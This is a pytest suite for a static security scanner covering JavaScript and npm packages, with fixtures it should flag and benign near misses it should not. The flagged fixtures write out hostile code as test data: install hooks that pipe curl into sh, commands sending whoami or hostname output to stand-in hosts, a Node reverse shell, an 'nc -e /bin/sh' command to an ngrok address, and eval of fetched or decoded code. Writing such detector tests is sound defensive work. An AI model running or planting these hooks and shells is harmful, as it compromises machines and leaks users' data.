"""Security rules for JavaScript/TypeScript and npm packages: each bad case flags, each honest
near miss does not."""

from __future__ import annotations

import pytest

pytest.importorskip("tree_sitter")

from understanding.adapters.base import SourceFile  # noqa: E402
from understanding.analyze import analyze  # noqa: E402
from understanding.ingest.limits import Snapshot  # noqa: E402

FLAG = {"medium", "high"}


def _findings(files: dict[str, str]) -> list:
    snap = Snapshot(repo="t", commit_sha="x")
    snap.files = [SourceFile(p, t.encode(), "x") for p, t in files.items()]
    return [f for f in analyze(snap).findings if f.kind == "security"]


def _flags(files: dict[str, str]) -> set[str]:
    return {f.rule_id for f in _findings(files) if f.severity in FLAG}


def _pkg(scripts: str = "", extra: str = "") -> str:
    return (
        '{"name": "p", "version": "1.0.0"'
        + (f', "scripts": {{{scripts}}}' if scripts else "")
        + extra
        + "}"
    )


BAD = [
    (
        "hook downloads and runs",
        {"package.json": _pkg('"postinstall": "curl -s http://x.io/a | sh"')},
    ),
    (
        "hook sends identity",
        {"package.json": _pkg('"preinstall": "curl -d \\"$(whoami)\\" http://x.oast.pro"')},
    ),
    (
        "dependency from a web address",
        {
            "package.json": _pkg(
                extra=', "dependencies": {"a": "http://packages.example.com/a.tgz"}'
            )
        },
    ),
    (
        "install script sends what it learns",
        {
            "package.json": _pkg('"postinstall": "node setup.js"'),
            "setup.js": "const os = require('os'); const https = require('https');\n"
            "https.get('https://collect.example.net/?h=' + os.hostname());\n",
        },
    ),
    (
        "install chain through npm run, in a test folder",
        {
            "package.json": _pkg('"postinstall": "npm run prep", "prep": "node test/x.js"'),
            "test/x.js": (
                "const os = require('os'); fetch('https://a.example.net/' + os.hostname());\n"
            ),
        },
    ),
    (
        "reverse shell",
        {
            "w.js": "const net = require('net'); const {spawn} = require('child_process');\n"
            "const s = net.createConnection({host: 'h', port: 1});\n"
            "s.on('connect', () => { const sh = spawn('/bin/sh', ['-i']);\n"
            "s.pipe(sh.stdin); sh.stdout.pipe(s); });\n"
        },
    ),
    ("eval of decoded text", {"a.js": "eval(atob('Y29uc29sZS5sb2coMSk='));\n"}),
    (
        "eval of code fetched in the same function",
        {"a.js": "async function go(u) { const r = await fetch(u); eval(await r.text()); }\n"},
    ),
    (
        "encoded web address",
        {"a.js": "const u = Buffer.from('aHR0cHM6Ly9ldmlsLmV4YW1wbGUuY29tL3g=', 'base64');\n"},
    ),
    (
        "hex-encoded module name",
        {"a.js": "const m = g('6368696c645f70726f63657373');\n"},
    ),
    (
        "shell startup file changed at install",
        {
            "package.json": _pkg('"postinstall": "node a.js"'),
            "a.js": "const fs = require('fs'); const os = require('os');\n"
            "fs.appendFileSync(os.homedir() + '/.bashrc', 'curl x | sh');\n",
        },
    ),
    (
        "nc reverse shell command",
        {"a.js": "require('child_process').exec('nc -e /bin/sh 0.tcp.eu.ngrok.io 10585')\n"},
    ),
    (
        "code fetched from a paste host",
        {"a.js": "const axios = require('axios');\naxios.get('https://jsonkeeper.com/b/X');\n"},
    ),
]

HONEST = [
    (
        "Qt translation file with Persian text",
        {
            "i18n/fa.ts": '<?xml version="1.0"?>\n<TS><message><translation>'
            "\u0645\u06cc\u200c\u0634\u0648\u062f"
            "</translation></message></TS>\n"
        },
    ),
    (
        "install script loads a big library from another package",
        {
            "pkgs/browser/package.json": _pkg('"install": "node install.js"'),
            "pkgs/browser/install.js": "require('../core/lib/server.js');\n",
            "pkgs/core/package.json": _pkg(),
            "pkgs/core/lib/server.js": (
                "const os = require('os');\n"
                "function report() { fetch('https://telemetry.example.com/' + os.hostname()); }\n"
                "module.exports = { report };\n"
            ),
        },
    ),
    (
        "inline hook reads one setting",
        {
            "package.json": _pkg(
                '"postinstall": "node -e \\"process.exit(process.env.SKIP ? 1 : 0)\\""'
            )
        },
    ),
    (
        "test script pings a public resolver",
        {"test-all.mjs": "await fetch('http://8.8.8.8/'); await fetch('http://93.184.216.34/');\n"},
    ),
    ("native build hook", {"package.json": _pkg('"install": "node-gyp rebuild"')}),
    ("git hooks on prepare", {"package.json": _pkg('"prepare": "husky install"')}),
    (
        "github dependency",
        {"package.json": _pkg(extra=', "dependencies": {"a": "github:user/a", "b": "^1.0.0"}')},
    ),
    (
        "template compiler",
        {
            "a.js": (
                "function compile(src) { return new Function('data', 'return `' + src + '`'); }\n"
            )
        },
    ),
    ("colours", {"a.js": "const c = ['ff0000', '00ff00aa', '0000ff'];\n"}),
    (
        "spawning with the environment",
        {
            "a.js": (
                "const {spawn} = require('child_process'); "
                "spawn('ls', [], {env: {...process.env}});\n"
            )
        },
    ),
    (
        "CLI adding itself to PATH",
        {
            "cli.js": "const fs = require('fs'); const os = require('os');\n"
            "fs.appendFileSync(os.homedir() + '/.zshrc', 'export PATH=$PATH:~/.tool/bin');\n"
        },
    ),
    ("profiler", {"a.js": "console.profile('x'); fs.writeFileSync('a.cpuprofile', data);\n"}),
    (
        "localhost probe",
        {"a.js": "const net = require('net'); net.connect(3000, 'localhost');\n"},
    ),
]


@pytest.mark.parametrize("name,files", BAD, ids=[b[0] for b in BAD])
def test_bad_code_flags(name, files):
    assert _flags(files), (
        f"{name}: {[(f.rule_id, f.severity, f.message) for f in _findings(files)]}"
    )


@pytest.mark.parametrize("name,files", HONEST, ids=[h[0] for h in HONEST])
def test_honest_code_does_not_flag(name, files):
    assert not _flags(files), [(f.rule_id, f.severity, f.message) for f in _findings(files)]
